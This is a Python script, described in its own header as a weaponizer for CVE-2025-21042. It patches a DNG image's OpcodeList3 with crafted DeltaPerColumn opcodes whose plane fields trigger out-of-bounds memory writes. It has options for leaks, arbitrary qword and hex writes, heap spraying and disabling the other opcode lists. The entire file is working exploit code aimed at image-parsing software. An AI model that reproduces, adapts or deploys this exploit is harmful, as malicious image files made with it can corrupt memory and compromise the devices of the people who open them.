#!/usr/bin/env python3
# build_poc.py -- CVE-2025-21042 DNG weaponizer
import struct, sys, argparse
import numpy as np

T_STRIP, T_OL1, T_OL2, T_OL3 = 273, 51008, 51009, 51022
SZ = {1:1,2:1,3:2,4:4,5:8,6:1,7:1,8:2,9:4,10:8,11:4,12:8}
A_PLANE, A_PLANES = 16, 20          # offsets inside AreaSpec

def hw2f32(blob):
    assert len(blob) % 2 == 0
    h = np.frombuffer(blob, dtype='<u2').view(np.float16)
    return h.astype(np.float32).astype('<f4').tobytes()

def q(x): return struct.pack('<Q', x)

class T:
    def __init__(s, b):
        s.b = b
        s.e = {'II':'<', 'MM':'>'}[b[:2].decode()]
        s.ifd = s.u32(4)
    def u16(s,o): return struct.unpack_from(s.e+'H', s.b, o)[0]
    def u32(s,o): return struct.unpack_from(s.e+'I', s.b, o)[0]
    def ents(s):
        n = s.u16(s.ifd); d = {}
        for i in range(n):
            p = s.ifd+2+i*12
            tag, typ, cnt = struct.unpack_from(s.e+'HHI', s.b, p)
            d[tag] = (typ, cnt, p+8)
        return d
    def data(s, d, tag):
        typ, cnt, vo = d[tag]
        size = SZ[typ]*cnt
        off = vo if size <= 4 else s.u32(vo)
        return off, size

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('base'); ap.add_argument('out', nargs='?')
    ap.add_argument('--plane', type=int, default=None)
    ap.add_argument('--planes', type=int, default=None)
    ap.add_argument('--writes', type=int, default=None)
    ap.add_argument('--image-planes', type=int, default=5123)
    ap.add_argument('--hex', nargs='+')
    ap.add_argument('--qword', nargs='+')
    ap.add_argument('--leak', action='store_true')
    ap.add_argument('--image', default=None)
    ap.add_argument('--victim', action='store_true')
    ap.add_argument('--count', type=int, default=1, help='number of DeltaPerColumn ops')
    ap.add_argument('--plane-start', type=int, default=None)
    ap.add_argument('--plane-step', type=int, default=1)
    ap.add_argument('--trigger-plane', type=int, default=None)
    ap.add_argument('--trigger-planes', type=int, default=None)
    ap.add_argument('--kill-ol12', action='store_true')
    ap.add_argument('--show', action='store_true')
    a = ap.parse_args()

    b = bytearray(open(a.base,'rb').read())
    t = T(b); d = t.ents()
    if T_OL3 not in d: sys.exit('no OpcodeList3')

    off, size = t.data(d, T_OL3)
    n = struct.unpack_from('>I', b, off)[0]
    p, area, tmpl = off+4, None, None
    for _ in range(n):
        oid, ver, fl, ps = struct.unpack_from('>IIII', b, p)
        if oid == 11 and area is None:
            area, tmpl = bytes(b[p+16:p+48]), (ver, fl)
        p += 16+ps
    if area is None: sys.exit('no DeltaPerColumn opcode to copy')

    f = struct.unpack('>8I', area)
    if a.show:
        print('AreaSpec  t=%d l=%d b=%d r=%d plane=%d planes=%d rp=%d cp=%d' % f)
        return

    if a.plane is None and a.plane_start is None: sys.exit('need --plane or --plane-start')
    if a.leak:    words = b'\x66\x66'
    elif a.qword: words = b''.join(q(int(x,0)) for x in a.qword)
    elif a.hex:   words = b''.join(struct.pack('<H', int(x,16)) for x in a.hex)
    else: sys.exit('need --hex/--qword/--leak')

    if a.planes is not None:   planes = a.planes
    elif a.writes is not None: planes = a.writes + a.plane - a.image_planes
    else:                      planes = a.plane

    def op(pl, pls, w):
        ar = bytearray(area)
        struct.pack_into('>II', ar, A_PLANE, pl, pls)
        params = bytes(ar) + struct.pack('>I', len(w)//2) + hw2f32(w)
        return struct.pack('>IIII', 11, tmpl[0], tmpl[1], len(params)) + params

    ops = []
    for i in range(a.count):
        pl = (a.plane_start + i*a.plane_step) if a.plane_start is not None else a.plane
        pls = pl - a.image_planes  # planes حسابياً
        ops.append(op(pl, pls, words))
        if a.victim:
            ops.append(op(pl, pls, b'\x00\x00'))

    blob = struct.pack('>I', len(ops)) + b''.join(ops)
    while len(b) % 4: b.append(0)
    noff = len(b); b += blob

    typ, cnt, vo = d[T_OL3]
    struct.pack_into(t.e+'I', b, vo-4, len(blob))
    struct.pack_into(t.e+'I', b, vo, noff)

    if a.kill_ol12:
        for tg in (T_OL1, T_OL2):
            if tg in d:
                struct.pack_into(t.e+'HHI', b, d[tg][2]-4, tg, 7, 0)

    if a.image:
        img = open(a.image,'rb').read()
        if T_STRIP in d:
            so, ss = t.data(d, T_STRIP)
            if len(img) > ss: sys.exit('image patch too big')
            b[so:so+len(img)] = img

    open(a.out,'wb').write(b)
    if a.plane is not None:
        print('wrote %s plane=%d planes=%d writes=%d target=raw+%d'
              % (a.out, a.plane, planes, a.image_planes + planes - a.plane, a.plane*2))
    else:
        print('wrote %s spray start=%d..%d count=%d%s' %
              (a.out, a.plane_start, a.plane_start + a.count - 1, a.count,
               ' +trigger' if a.trigger_plane else ''))

main()
